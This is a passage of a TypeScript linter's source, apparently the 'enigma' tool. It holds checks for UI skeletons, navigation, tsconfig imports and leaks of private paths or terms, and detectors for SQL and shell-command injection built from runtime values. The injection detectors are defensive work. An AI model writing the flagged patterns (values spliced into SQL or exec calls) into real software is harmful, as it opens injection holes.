        if (!anchors.includes(i) && SCREEN_PLACEHOLDER_DECL.test(line) && !COMMENT_LINE.test(line)) anchors.push(i);
    });
    const out: { line: number; detail: string; }[] = [];
    for (const i of anchors.sort((a, b) => a - b)) {
        if (ALLOW_STATIC_SKELETON.test(lines[i - 1] ?? "")) continue;
        let placeholders = 0;
        let copy = false;
        let marked = false;
        for (let j = i; j < lines.length && j - i < VIEW_BODY_LOOKAHEAD; j++) {
            const body = lines[j]!;
            // The component's own end at column 0: `}` for a function, `);` for an arrow returning JSX.
            if (j > i && /^(?:\}|\);?\s*$)/.test(body)) break;
            if (ALLOW_STATIC_SKELETON.test(body)) marked = true;
            if (COMMENT_LINE.test(body)) continue;
            if (PLACEHOLDER_ELEMENT.test(body)) placeholders++;
            const textLine = LITERAL_TEXT_LINE.test(body) && />\s*$/.test(lines[j - 1] ?? "") && /^\s*</.test(lines[j + 1] ?? "");
            if (VIEW_CHROME_HEADING.test(body) || LITERAL_TEXT.test(body) || textLine || STATIC_COPY.test(body) || COPY_COMPONENT.test(body)) copy = true;
        }
        if (marked || copy || placeholders === 0) continue;
        const name = SCREEN_PLACEHOLDER_DECL.exec(lines[i]!)?.[1] ?? "the route's loading frame";
        out.push({ line: i + 1, detail: `${name} draws ${placeholders} placeholder line(s) and no title, label or literal copy: the copy known before the request is grey too` });
    }
    return out;
}

/** The file is navigation chrome: a sidebar, a nav menu, or a nav config. */
const NAV_FILE_SIGNAL = /\bsidebar|<\s*nav\b|\bnav(igation)?(Items|Links|Entries|Config|Menu)\b|\b(NAV|MENU)_ITEMS\b|\bmenuItems\b/i;

/** One destination: an object entry pointing at a route, or a link element inside the nav. */
const NAV_ENTRY = /\b(href|to|url)\s*:\s*["'`/]|<\s*(Link|NavLink|a|SidebarMenuButton|SidebarLink|NavItem)\b[^>]*\b(href|to)\s*=/;

/** Anything that structures the list: group/section keys, group components, or a heading per group. */
const NAV_GROUP_SIGNAL = /\b(group|section|category|heading|groupLabel)s?\s*:|\bitems\s*:\s*\[|<\s*(SidebarGroup|SidebarGroupLabel|NavGroup|NavSection|SidebarSection|MenuGroup|optgroup)\b|\bgroupBy\s*\(/i;

const ALLOW_FLAT_NAV = /enigma:allow-flat-nav/;

const FLAT_NAV_LIMIT = 8;

/**
 * A navigation list longer than FLAT_NAV_LIMIT with nothing grouping it.
 *
 * Every entry past the limit is reported, not just one: the turn-end sweep keeps only findings on
 * ADDED lines, so a single anchor on a pre-existing entry would go silent on the case the rule is
 * for - a nav that grows by one more screen.
 */
export function navFlatList(content: string): { line: number; detail: string; }[] {
    if (NAV_GROUP_SIGNAL.test(content) || ALLOW_FLAT_NAV.test(content)) return [];
    const lines = content.split("\n");
    // The nav signal comes from code, not prose: a hub page of cards whose doc comment mentions
    // "the app's sidebar" was the measured false positive.
    if (!lines.some((l) => !COMMENT_LINE.test(l) && NAV_FILE_SIGNAL.test(l))) return [];
    const entries: number[] = [];
    for (let i = 0; i < lines.length; i++) {
        if (!COMMENT_LINE.test(lines[i]!) && NAV_ENTRY.test(lines[i]!)) entries.push(i);
    }
    if (entries.length <= FLAT_NAV_LIMIT) return [];
    return entries.slice(FLAT_NAV_LIMIT).map((i) => ({
        line: i + 1,
        detail: `${entries.length} destinations in one flat list with no labelled groups`,
    }));
}

/**
 * Whether a `loading.tsx` covers this route, at its own segment or any ancestor up to the app root.
 *
 * Bounded by the PROJECT: without that bound the walk stopped only at an `app`/`pages`/`src` segment
 * or the filesystem root, so a route with no such ancestor read the worktree's parent, the home
 * directory and the drive root - and a stray `loading.tsx` in any of them silently cleared a BLOCK
 * rule for a route in a different repository.
 */
function nearestLoadingBoundary(file: string): boolean {
    const root = findProjectRoot(file);
    let dir = dirname(resolve(file));
    for (let i = 0; i < 20; i++) {
        try {
            if (readdirSync(dir).some((name) => LOADING_BOUNDARY_FILE.test(name))) return true;
        } catch { return false; }
        // No project root means no bound to walk within, so the route's own segment is all that is read.
        if (!root || dir === root || /[\\/](app|pages|src)$/.test(dir)) return false;
        const parent = dirname(dir);
        if (parent === dir) return false;
        dir = parent;
    }
    return false;
}

// --- TypeScript module graph: path aliases and import specifiers ----------------------
//
// Three rules share this block. What they have in common is that none of them can be decided
// from the edited line alone: whether a `.js` in a specifier is required, whether an alias
// exists to import through, and where that alias points are all properties of the project's
// tsconfig, which is why they are coded checks rather than rule patterns.

/**
 * Any module specifier the file imports: `from "x"`, a bare `import "x"`, `import("x")`,
 * `require("x")`. The static forms are ANCHORED at the start of a line, which is what keeps an
 * import statement written as DATA out of the results - a test, a codemod or a generator holds
 * `'import { a } from "./a.js"'` inside a string literal, and an unanchored `from` matched it.
 * `[^;]*?` still crosses newlines, so a brace list spread over several lines is one statement.
 */
const SPECIFIER = /^[ \t]*(?:import|export)\b[^;]*?\bfrom\s*["']([^"']+)["']|^[ \t]*import\s*["']([^"']+)["']|\bimport\(\s*["']([^"']+)["']|\brequire\(\s*["']([^"']+)["']/gm;

/** Module extensions that never belong in a specifier when the bundler resolves the import. */
const MODULE_EXT = /\.(ts|tsx|mts|cts|js|jsx|mjs|cjs)$/i;

/** The half of MODULE_EXT that can legitimately name a real file: a JS module imported from TS. */
const JS_EXT = /\.(js|jsx|mjs|cjs)$/i;

/** tsconfig.json lookups are repeated for every file in a directory, so the read is cached per dir. */
const tsconfigCache = new Map<string, { dir: string; text: string; } | null>();

/**
 * The nearest tsconfig.json at or above a file, with its directory. Read as TEXT, never parsed:
 * a real tsconfig carries comments and trailing commas, so JSON.parse would throw on exactly the
 * hand-written files this has to read. Every consumer below matches a specific key instead.
 */
function nearestTsconfig(file: string): { dir: string; text: string; } | null {
    let dir = dirname(resolve(file));
    const seen: string[] = [];
    for (let i = 0; i < 20; i++) {
        const cached = tsconfigCache.get(dir);
        if (cached !== undefined) {
            for (const d of seen) tsconfigCache.set(d, cached);
            return cached;
        }
        seen.push(dir);
        const candidate = join(dir, "tsconfig.json");
        if (existsSync(candidate)) {
            let found: { dir: string; text: string; } | null = null;
            try { found = { dir, text: readFileSync(candidate, "utf8") }; } catch { found = null; }
            for (const d of seen) tsconfigCache.set(d, found);
            return found;
        }
        const parent = dirname(dir);
        if (parent === dir) break;
        dir = parent;
    }
    for (const d of seen) tsconfigCache.set(d, null);
    return null;
}

/** The `@/*` -> `./src/*` alias a tsconfig declares, as an absolute root and the prefix to write. */
function pathAlias(cfg: { dir: string; text: string; }): { prefix: string; root: string; } | null {
    const m = /["']([^"']+)\/\*["']\s*:\s*\[\s*["']([^"']+)\/\*["']/.exec(cfg.text);
    if (!m) return null;
    const baseUrl = /["']baseUrl["']\s*:\s*["']([^"']+)["']/.exec(cfg.text)?.[1] ?? ".";
    return { prefix: m[1]!, root: resolve(cfg.dir, baseUrl, m[2]!) };
}

/** Every import specifier in a file, skipping the ones sitting on a comment or `enigma:` line. */
function specifiers(content: string): { spec: string; line: number; }[] {
    const lines = content.split("\n");
    const out: { spec: string; line: number; }[] = [];
    for (const m of content.matchAll(SPECIFIER)) {
        const spec = m[1] ?? m[2] ?? m[3] ?? m[4];
        if (!spec) continue;
        const line = content.slice(0, m.index).split("\n").length;
        const text = lines[line - 1] ?? "";
        if (COMMENT_LINE.test(text) || text.includes("enigma:")) continue;
        out.push({ spec, line });
    }
    return out;
}

/**
 * Relative specifiers carrying a module extension, in a project whose resolution is `bundler` or
 * `preserve`. The resolution mode is the whole precision story: under `node16`/`nodenext` - and
 * under plain Node ESM, which is what a `node`/`node10` project emitting ESM actually runs on -
 * the extension is REQUIRED, so flagging it there would be flagging correct code. Measured over
 * the reference corpus: 1448 extension-carrying specifiers live in such projects and are
 * deliberately left alone, against 99 in bundler-resolution projects where every one is noise.
 *
 * The second guard is the file system, and it applies to a JS extension ONLY: `./legacy.js` is
 * correct when a real `legacy.js` sits there (a JS module imported from TS under allowJs), so a
 * specifier resolving to a file that exists is not flagged. A TypeScript extension gets no such
 * pass - the source file always exists under its own name, so the check would never fire, and
 * `./thing.ts` is the shape that needs allowImportingTsExtensions and breaks on the day the
 * project emits.
 */
export function extensionImports(content: string, file: string): { line: number; detail: string; }[] {
    const cfg = nearestTsconfig(file);
    if (!cfg || !/["']module(?:Resolution)?["']\s*:\s*["'](?:bundler|preserve)["']/i.test(cfg.text)) return [];
    const dir = dirname(resolve(file));
    const out: { line: number; detail: string; }[] = [];
    for (const { spec, line } of specifiers(content)) {
        if (!/^\.\.?\//.test(spec) || !MODULE_EXT.test(spec)) continue;
        if (JS_EXT.test(spec) && existsSync(resolve(dir, spec))) continue; // really is a JS file
        out.push({ line, detail: `"${spec}" -> "${spec.replace(MODULE_EXT, "")}"` });
    }
    return out;
}

/**
 * Specifiers climbing two or more directories in a project that declares a path alias covering
 * the target. Both halves are required: the climb alone is correct code in a project with no
 * alias to use instead, and an alias that does not cover the target (a file outside the aliased
 * root) cannot be written any other way. Tests are excluded by the rule, because a runner that
 * has not been told about the alias (jest without moduleNameMapper) would fail to resolve it.
 */
export function deepRelativeImports(content: string, file: string): { line: number; detail: string; }[] {
    const cfg = nearestTsconfig(file);
    const alias = cfg && pathAlias(cfg);
    if (!alias) return [];
    const dir = dirname(resolve(file));
    const out: { line: number; detail: string; }[] = [];
    for (const { spec, line } of specifiers(content)) {
        if (!/^(?:\.\.\/){2,}/.test(spec)) continue;
        const target = resolve(dir, spec);
        const rel = target.slice(alias.root.length + 1).replace(/\\/g, "/");
        if (!target.startsWith(`${alias.root}${sep}`) || !rel) continue; // outside the aliased root
        out.push({ line, detail: `"${spec}" -> "${alias.prefix}/${rel}"` });
    }
    return out;
}

/**
 * A tsconfig.json that declares no path alias. Two guards keep it to the files where an alias is
 * actually the answer: a config that `extends` another may inherit `paths` (an accepted false
 * negative - the base is not read), and a config with no source directory beside it has nothing
 * to alias. Only the exact `tsconfig.json` basename is in scope, so the split configs a bundler
 * generates (tsconfig.node.json and friends, which exist to compile one config file) are out.
 */
export function missingPathAlias(content: string, file: string): { line: number; detail: string; }[] {
    if (/["'](?:paths|extends)["']\s*:/.test(content)) return [];
    const dir = dirname(resolve(file));
    const src = ["src", "app", "lib"].find((d) => existsSync(join(dir, d)));
    if (!src) return [];
    const anchor = content.split("\n").findIndex((l) => /["']compilerOptions["']/.test(l));
    return [{ line: anchor === -1 ? 1 : anchor + 1, detail: `no alias for ./${src}` }];
}

/**
 * One named-import statement: an optional default binding, an optional `type` keyword, the brace
 * list (which may span lines - `[^}]` crosses newlines), the specifier, and the rest of the line
 * so a trailing `// enigma:` note is part of the match.
 */
const NAMED_IMPORT = /^import[ \t]+(?:[\w$]+[ \t]*,[ \t]*)?(?:type[ \t]+)?\{([^}]*)\}[ \t]*from[ \t]*["']([^"']+)["'].*$/gm;

/**
 * Account names that are the placeholder rather than a person: CI runners, container defaults,
 * and the generic ones every tutorial uses. A developer whose home is `/home/runner` would
 * otherwise have every pipeline config in the repository reported at them.
 */
const GENERIC_ACCOUNTS = new Set(["runner", "root", "ubuntu", "debian", "vagrant", "node", "user", "users", "developer", "ec2-user", "codespace", "gitpod", "jenkins", "circleci", "travis", "docker", "app"]);

/**
 * The home directory of the account running the check, read from the environment first.
 * `homedir()` resolves from the OS account on some runtimes and ignores an overridden `HOME`,
 * so keying on it alone makes the rule untestable: a synthetic home never reaches it and the
 * check silently reports nothing.
 */
function operatorHome(): string {
    const env = process.platform === "win32" ? process.env.USERPROFILE : process.env.HOME;
    return env?.trim() || homedir();
}

/**
 * Lines carrying THIS machine's home directory - the operator's own environment about to be
 * committed (see the sec-operator-env-leak rule).
 *
 * Keyed on the REAL home path, not on a generic `C:\\Users\\<x>` shape, and that is the whole
 * design: a fixture, a path-parsing test, or a doc example that says `/home/alice` is correct
 * code and must never be flagged, while the same line carrying this machine's actual account
 * name tells every reader of the repository who wrote it and how their disk is laid out. The
 * comparison is against a value only this machine has, so the check is exact - it cannot fire
 * on anything the author did not take from their own environment.
 *
 * Three spellings of one home reach a file on Windows: the native `C:\\Users\\x` from a
 * traceback, `C:/Users/x` from anything that normalised the separators, and `/c/Users/x` from a
 * POSIX shell on the same box. All three are matched; the leaked value is never echoed back in
 * the finding, because the ledger and the terminal are not places to repeat it.
 */
export function operatorHomePathLeak(content: string): { line: number; detail: string; }[] {
    const re = operatorHomeRegex("i");
    if (re === null) return [];
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        if (re.test(lines[i]!)) out.push({ line: i + 1, detail: "the path resolves to this machine's home directory" });
    }
    return out;
}

let privateTermCache: { key: string; re: RegExp | null; } | undefined;

/**
 * Lines carrying one of the user's private terms (see the sec-private-term rule). The list and
 * the matcher are the commit guard's, so an edit and a commit can never disagree on a term.
 * The list is re-read on every call (one small file) and the matcher recompiled only when it
 * changed, so a term added mid-session applies to the next edit. The term is never echoed back.
 */
export function privateTermLeak(content: string): { line: number; detail: string; }[] {
    const terms = readPrivateTerms();
    const key = terms.join("\n");
    if (privateTermCache?.key !== key) privateTermCache = { key, re: privateTermMatcher(terms) };
    const re = privateTermCache.re;
    if (re === null) return [];
    return privateTermLines(content, re).map((line) => ({ line, detail: "a private term from your list" }));
}

/**
 * Lines carrying a domain, IP or email the user handed over in chat that is private in the
 * repository holding `file` (private-values.ts). Same rule and same never-echo contract as
 * privateTermLeak; a value the repository already carried when it was learned is public there.
 */
export function privateValueLeak(content: string, file: string): { line: number; detail: string; }[] {
    const re = privateMatcherFor(repoRootOf(file ? dirname(resolve(file)) : process.cwd()));
    if (re === null) return [];
    return privateValueLines(content, re).map((line) => ({ line, detail: "a domain, IP or email from your conversation, or the name of a private repository" }));
}

/**
 * `text` with every spelling of this machine's home directory replaced by `~`. For text that
 * leaves the machine on enigma's own behalf (a PR the gate writes): there the leak is not a
 * finding to report but output to correct before it is sent.
 */
export function redactOperatorHome(text: string): string {
    const re = operatorHomeRegex("gi");
    return re === null ? text : text.replace(re, "~");
}

/**
 * `text` as enigma may publish it: the operator's home replaced by `~` and every private term by
 * a neutral word. One entry point for every place the gate sends text, so a new kind of private
 * value is added here once instead of at each call site.
 */
export function redactPublished(text: string): string {
    return redactPrivateTerms(redactOperatorHome(text));
}

/** The regex matching this machine's home in all three spellings, or null for a generic account. */
function operatorHomeRegex(flags: string): RegExp | null {
    const home = operatorHome();
    if (!home || home.length < 6) return null;
    const account = home.replace(/[\\/]+$/, "").split(/[\\/]/).pop() || "";
    if (!account || GENERIC_ACCOUNTS.has(account.toLowerCase())) return null;
    const forms = [home];
    const drive = /^([A-Za-z]):[\\/](.*)$/.exec(home);
    if (drive) forms.push(`/${drive[1]!.toLowerCase()}/${drive[2]}`);
    // Separators are interchangeable in every form, so one regex covers all of them. Each
    // segment is escaped on its own and the separators are inserted afterwards, or the escape
    // backslashes would themselves be rewritten as separator classes and an account name
    // carrying any metacharacter (`first.last`) would build a regex that cannot match its
    // own home. The trailing boundary keeps a longer neighbour out (`/home/dev` is not
    // `/home/developer`), while still allowing the path to end a sentence.
    const alt = forms.map((f) => f.split(/[\\/]/).map((s) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("[\\\\/]")).join("|");
    try { return new RegExp(`(?:${alt})(?![A-Za-z0-9_-]|\\.[A-Za-z0-9_-])`, flags); } catch { return null; }
}

// --- injection: a runtime value spliced into code another interpreter runs ----------------

/** A string literal as the language reads it: its raw body, where it ends, and whether it splices values in. */
interface StringLiteral { body: string; end: number; interpolated: boolean; }

/**
 * The string literal starting at `start` (after any whitespace), or null when the next token is not one.
 *
 * Read by the language's own rules rather than by regex, because the bodies these checks judge
 * routinely span lines (a multi-line SQL template, a Python triple-quoted f-string) and carry
 * nested expressions (`${ids.map((id) => `'${id}'`)}`) that a line regex cuts in half. A JS
 * template is interpolated when it holds a `${`; a Python string when it is an f-string.
 */
function readStringLiteral(src: string, start: number, python: boolean): StringLiteral | null {
    let i = start;
    while (i < src.length && /\s/.test(src[i]!)) i++;
    let fString = false;
    if (python) {
        const prefix = /^[rRbBuUfF]{1,2}(?=["'])/.exec(src.slice(i, i + 3));
        if (prefix) { fString = /f/i.test(prefix[0]); i += prefix[0].length; }
    }
    const quote = src[i];
    if (quote !== "\"" && quote !== "'" && (python || quote !== "`")) return null;
    if (quote === "`") {
        let depth = 0;
        let interpolated = false;
        for (let j = i + 1; j < src.length; j++) {
            const ch = src[j];
            if (depth === 0 && ch === "\\") { j++; continue; }
            if (depth === 0 && ch === "`") return { body: src.slice(i + 1, j), end: j + 1, interpolated };
            if (depth === 0 && ch === "$" && src[j + 1] === "{") { depth = 1; interpolated = true; j++; continue; }
            if (depth > 0 && ch === "{") depth++;
            else if (depth > 0 && ch === "}") depth--;
        }
        return null;
    }
    const triple = python && src.startsWith(quote.repeat(3), i);
    const close = triple ? quote.repeat(3) : quote;
    for (let j = i + close.length; j < src.length; j++) {
        if (src[j] === "\\") { j++; continue; }
        if (!triple && src[j] === "\n") return null;
        if (src.startsWith(close, j)) {
            const body = src.slice(i + close.length, j);
            return { body, end: j + close.length, interpolated: fString && /\{(?!\{)/.test(body.replace(/\{\{/g, "")) };
        }
    }
    return null;
}

/**
 * Longer than this and a line is a minified bundle, not source: a single line then holds a whole
 * library, whose code generators (ajv's `new Function`, a query builder's placeholder list) read as
 * the defect with none of the surrounding names that would explain them.
 */
const MINIFIED_LINE = 400;

/** What may precede a call on its line: the start of an expression, not a word in a sentence. */
const CALL_LEAD_JS = /(?:^|[=(,:[{;!&|?+>]|\breturn|\bawait|\bthrow|\bvoid)\s*$/;
const CALL_LEAD_PY = /(?:^|[=(,:[{]|\breturn|\bawait|\byield)\s*$/;

/**
 * Whether the text before a match on its line leaves it inside a string literal (an odd count of
 * one unescaped quote kind): `detail: "a call like eval(x)"` is prose about the call, not the call.
 */
function insideStringOnLine(lead: string, python: boolean): boolean {
    const quotes = python ? ["\"", "'"] : ["\"", "'", "`"];
    return quotes.some((q) => ((lead.match(new RegExp(`(?<!\\\\)${q}`, "g"))?.length ?? 0) % 2) === 1);
}

/** 1-based line of a character offset. */
function lineOfOffset(src: string, index: number): number {
    return src.slice(0, index).split("\n").length;
}

/** The text of a call's argument list, from just after `(` to its matching `)`, skipping string literals. */
function callArguments(src: string, open: number, python: boolean): string {
    let depth = 1;
    let i = open + 1;
    // Bounded so a pathological file (an unbalanced paren in a minified line) cannot stall the hook.
    const limit = Math.min(src.length, open + 8000);
    while (i < limit && depth > 0) {
        const ch = src[i]!;
        if (ch === "\"" || ch === "'" || ch === "`" || (python && /[rRbBuUfF]/.test(ch) && /["']/.test(src[i + 1] ?? ""))) {
            const lit = readStringLiteral(src, i, python);
            if (lit) { i = lit.end; continue; }
        }
        if (ch === "(") depth++;
        else if (ch === ")") depth--;
        i++;
    }
    return src.slice(open + 1, i - 1);
}

/** What follows a string literal: the operator that turns it into a built string, if any. */
function builtBy(src: string, end: number, python: boolean): "concat" | "percent" | "format" | null {
    const rest = src.slice(end, end + 40);
    if (/^\s*\+/.test(rest)) {
        // Only a VALUE operand builds the string: `"grep ... " + "src/ bin/"` is one literal split
        // over two lines for width, and a chain of literals is still a literal.
        const next = readStringLiteral(src, src.indexOf("+", end) + 1, python);
        if (!next || next.interpolated) return "concat";
        return builtBy(src, next.end, python);
    }
    if (python && /^\s*%\s*[\w(\[{]/.test(rest)) return "percent";
    if (python && /^\s*\.format\s*\(/.test(rest)) return "format";
    return null;
}

/**
 * The interpolated expressions of a string body: `${expr}` in a JS template, `{expr}` in a Python
 * f-string (a doubled `{{` is a literal brace there). Each comes with the text just before it,
 * which is how the SQL check tells a VALUE position from an identifier one.
 */
function interpolations(body: string, python: boolean): { expr: string; before: string; at: number; }[] {
    const out: { expr: string; before: string; at: number; }[] = [];
    const open = python ? "{" : "${";
    for (let i = 0; i < body.length; i++) {
        if (python && body.startsWith("{{", i)) { i++; continue; }
        if (!body.startsWith(open, i)) continue;
        let depth = 1;
        let j = i + open.length;
        for (; j < body.length && depth > 0; j++) {
            if (body[j] === "{") depth++;
            else if (body[j] === "}") depth--;
        }
        out.push({ expr: body.slice(i + open.length, j - 1), before: body.slice(Math.max(0, i - 24), i), at: i });
        i = j - 1;
    }
    return out;
}

/** A module constant by construction (SCREAMING_CASE): an author-controlled value, not input. */
const CONSTANT_EXPR = /^\s*[A-Z][A-Z0-9_]*(?:\.[A-Z][A-Z0-9_]*)*\s*$/;

/** A statement that reads or writes rows. DDL (ALTER, CREATE, DROP, PRAGMA) names identifiers, which no driver can bind. */
const SQL_DML = /\b(?:SELECT\b[\s\S]*?\bFROM|INSERT\s+INTO|UPDATE\s+\S+\s+SET|DELETE\s+FROM)\b/i;

/** Text that ends in a VALUE position: a comparison, a LIKE, an IN list or a VALUES list. */
const SQL_VALUE_POSITION = /(?:[=<>]|\bLIKE|\bIN\s*\(|\bVALUES\s*\()\s*'?%?$/i;

/**
 * Whether text ends INSIDE a single-quoted SQL string - an odd number of quotes so far - which is a
 * value position whatever precedes it. Parity, not "ends with a quote": in `'current'${clause}` the
 * quote before the interpolation CLOSES a string, and the clause after it is more SQL, not a value.
 * A doubled '' escape adds two and leaves the parity alone.
 */
function insideSqlQuote(text: string): boolean {
    return ((text.match(/'/g)?.length ?? 0) % 2) === 1;
}

/** A call that records a value and hands back its placeholder (`params.add(v)` returning `$3`). */
const SQL_PLACEHOLDER_BUILDER = /\b\w*(?:params|vars|values|args|bindings?)\.(?:add|bind|next|push)\s*\(/i;

/**
 * Whether a bare name was bound to a PLACEHOLDER rather than a value in this file:
 * `const wsId = params.add(id)`, `const marks = ids.map(() => "?").join(",")`.
 */
function placeholderBinding(content: string, expr: string): boolean {
    const name = /^\s*([A-Za-z_][\w]*)\s*$/.exec(expr)?.[1];
    if (!name) return false;
    const bind = new RegExp(`(?:const|let|var)\\s+${name}\\s*=\\s*([^;\\n]+)`).exec(content);
    return !!bind && (SQL_PLACEHOLDER_BUILDER.test(bind[1]!) || SQL_SAFE_EXPR.test(bind[1]!));
}

/**
 * An interpolated expression that is not a raw value: a placeholder list being generated
 * (`${ids.map(() => "?").join(",")}`), an explicit escape or quote call, or a number coercion.
 */
const SQL_SAFE_EXPR = /["'`]\?["'`]|placeholder|escape|quote|saniti[sz]|sqlstring|pgFormat|\bformat\s*\(|\bNumber\s*\(|\bparseInt\s*\(|\bparseFloat\s*\(|\bint\s*\(|\bfloat\s*\(|\.length\b/i;

/** The query APIs that take SQL TEXT, in JS/TS (drivers, knex, sequelize, Prisma's unsafe pair, postgres.js). */
const SQL_CALL_JS = /(?:\.(?:query|execute|exec|prepare|raw|unsafe|\$queryRawUnsafe|\$executeRawUnsafe)|(?<![.\w$])(?:query|execute))\s*\(/g;

/** The query APIs that take SQL TEXT, in Python (DB-API cursors, SQLAlchemy, Django, pandas). */
const SQL_CALL_PY = /(?:\.(?:execute|executemany|executescript|exec_driver_sql|raw|mogrify)|(?<![.\w])(?:text|read_sql|read_sql_query))\s*\(/g;

/** Whether a string's body places a runtime value into the SQL, given how the string was built. */
function sqlValueSpliced(lit: StringLiteral, how: ReturnType<typeof builtBy>, python: boolean, content: string): string | null {
    if (!SQL_DML.test(lit.body)) return null;
    if (lit.interpolated) {
        for (const part of interpolations(lit.body, python)) {
            if (!SQL_VALUE_POSITION.test(part.before) && !insideSqlQuote(lit.body.slice(0, part.at))) continue;
            // `IN (${marks})` is the SAFE idiom when `marks` is a generated "?, ?, ?" list, and a
            // bare name cannot say which it is; only a list JOINED from values in place proves it.
            if (/\bIN\s*\(\s*$/i.test(part.before) && !/\bjoin\s*\(/.test(part.expr)) continue;
            if (SQL_SAFE_EXPR.test(part.expr) || SQL_PLACEHOLDER_BUILDER.test(part.expr) || CONSTANT_EXPR.test(part.expr) || placeholderBinding(content, part.expr)) continue;
            return `\`${part.expr.trim().slice(0, 40)}\` is spliced into the statement`;
        }
        return null;
    }
    if (how === "concat" && (SQL_VALUE_POSITION.test(lit.body.trimEnd()) || insideSqlQuote(lit.body))) return "a value is concatenated into the statement";
    if ((how === "percent" || how === "format") && /(?:(?:[=<>]|\bLIKE|\bIN\s*\(|\bVALUES\s*\()\s*'?%?|'%?)(?:%[sdr]|%\(\w+\)[sdr]|\{\w*\})/i.test(lit.body)) {
        return how === "percent" ? "the statement is built with the % operator" : "the statement is built with .format()";
    }
    return null;
}

/**
 * SQL text built from a runtime value and handed to an API that runs it as-is.
 *
 * Precise on three counts, each measured: the string must be a DML statement (DDL names tables and
 * columns, which no driver can bind, so an interpolated identifier there is not this defect); the
 * value must sit in a VALUE position - after a comparison, LIKE, IN or VALUES, or inside quotes -
 * so `SELECT MIN(${col}) FROM t` (an identifier expression) is left alone; and a generated
 * placeholder list, an explicit escape/quote call, a number coercion or a SCREAMING_CASE constant
 * does not count. The whole literal is read, however many lines it spans.
 */
export function sqlBuiltFromValues(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (const m of content.matchAll(python ? SQL_CALL_PY : SQL_CALL_JS)) {
        const open = m.index + m[0].length - 1;
        const lit = readStringLiteral(content, open + 1, python);
        if (!lit) continue;
        const detail = sqlValueSpliced(lit, builtBy(content, lit.end, python), python, content);
        if (!detail) continue;
        const line = lineOfOffset(content, m.index);
        const span = content.slice(m.index, lit.end);
        if (COMMENT_LINE.test(lines[line - 1]!) || lines[line - 1]!.length > MINIFIED_LINE || /enigma:/.test(lines[line - 1]!) || /enigma:/.test(span)) continue;
        out.push({ line, detail });
    }
    return out;
}

/** An interpolated value that has been made safe for a shell on purpose, or cannot carry one. */
const SHELL_SAFE_EXPR = /quote|escape|saniti[sz]|shlex|shellwords/i;

/** Whether a command string splices in a value no quoting function vouched for. */
function shellValueSpliced(lit: StringLiteral, how: ReturnType<typeof builtBy>, python: boolean): string | null {
    if (lit.interpolated) {
        // The PROGRAM slot (the first word) is left alone: it names what runs, execFile needs it
        // too, and `${npm} install` choosing between npm and npm.cmd is not an argument anyone passes.
        const raw = interpolations(lit.body, python).filter((p) => !SHELL_SAFE_EXPR.test(p.expr) && !CONSTANT_EXPR.test(p.expr) && !/^\s*$/.test(lit.body.slice(0, p.at)));
        return raw.length ? `\`${raw[0]!.expr.trim().slice(0, 40)}\` is spliced into the command` : null;
    }
    if (how === "concat") return "a value is concatenated into the command";
    if (how === "percent" || how === "format") return how === "percent" ? "the command is built with the % operator" : "the command is built with .format()";
    return null;
}

/** Local names bound to child_process as a namespace (`import * as cp`, `const cp = require(...)`). */
function childProcessNamespaces(content: string): string[] {
    const names = new Set<string>();
    const ns = /(?:import\s*\*\s*as\s+(\w+)\s+from\s*|(?:const|let|var)\s+(\w+)\s*=\s*require\(\s*)["'](?:node:)?child_process["']/g;
    for (const m of content.matchAll(ns)) names.add((m[1] ?? m[2])!);
    return [...names];
}

/**
 * A shell command built from a runtime value. In JS/TS only calls that really reach child_process
 * count (the same binding analysis as proc-windows-hide, plus namespace imports and a promisified
 * exec), which is what keeps `db.exec(...)`, `regex.exec(...)` and an ssh client's `exec` out:
 * `exec`/`execSync` always run a shell, `spawn`/`execFile` only with `shell: true`. In Python,
 * `os.system`, `os.popen`, `subprocess.getoutput` and `create_subprocess_shell` always run one and
 * the other subprocess calls only with `shell=True`. A value passed through a quoting function
 * (`shlex.quote`, `shell-quote`, a local `quoteArg`) or a SCREAMING_CASE constant does not count.
 */
export function shellCommandFromValues(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    let call: RegExp;
    let alwaysShell: (name: string) => boolean;
    if (python) {
        call = /(?<![.\w])(?:subprocess\.(run|call|Popen|check_output|check_call|getoutput|getstatusoutput)|os\.(system|popen)|(?:asyncio\.)?(create_subprocess_shell))\s*\(/g;
        alwaysShell = (name) => /^(?:getoutput|getstatusoutput|system|popen|create_subprocess_shell)$/.test(name);
    } else {
        const bound = spawnerBindings(content);
        const promisified = [...content.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*(?:util\.)?promisify\(\s*(\w+)\s*\)/g)]
            .filter((p) => bound.includes(p[2]!) && /^exec(?:Sync)?$/.test(p[2]!)).map((p) => p[1]!);
        const names = [...bound, ...promisified];
        const spaces = childProcessNamespaces(content);
        if (!names.length && !spaces.length) return [];
        const alts = [...names.map((n) => `(?<![.\\w$])(${n})`), ...spaces.map((s) => `\\b${s}\\.(exec|execSync|spawn|spawnSync|execFile|execFileSync)`)];
        call = new RegExp(`(?:${alts.join("|")})\\s*\\(`, "g");
        // A promisified exec is still exec; anything else is judged by the name it was imported as.
        const origin = new Map<string, string>();
        for (const m of content.matchAll(/(?:import|(?:const|let|var))\s*\{([^}]*)\}\s*(?:from\s*|=\s*require\(\s*)["'](?:node:)?child_process["']/g)) {
            for (const part of m[1]!.split(",")) {
                const [orig, alias] = part.trim().split(/\s+as\s+/).map((s) => s.trim());
                if (orig) origin.set(alias || orig, orig);
            }
        }
        for (const p of promisified) origin.set(p, "exec");
        alwaysShell = (name) => /^exec(?:Sync)?$/.test(origin.get(name) ?? name);
    }
    for (const m of content.matchAll(call)) {
        const name = m.slice(1).find(Boolean)!;
        const open = m.index + m[0].length - 1;
        const lit = readStringLiteral(content, open + 1, python);
        if (!lit) continue;
        const args = callArguments(content, open, python);
        if (!alwaysShell(name) && !(python ? /\bshell\s*=\s*True\b/ : /\bshell\s*:\s*true\b/).test(args)) continue;
        const detail = shellValueSpliced(lit, builtBy(content, lit.end, python), python);
        if (!detail) continue;
        const line = lineOfOffset(content, m.index);
        if (COMMENT_LINE.test(lines[line - 1]!) || lines[line - 1]!.length > MINIFIED_LINE || /enigma:/.test(lines[line - 1]!) || /enigma:/.test(args)) continue;
        out.push({ line, detail: `${name}: ${detail}` });
    }
    return out;
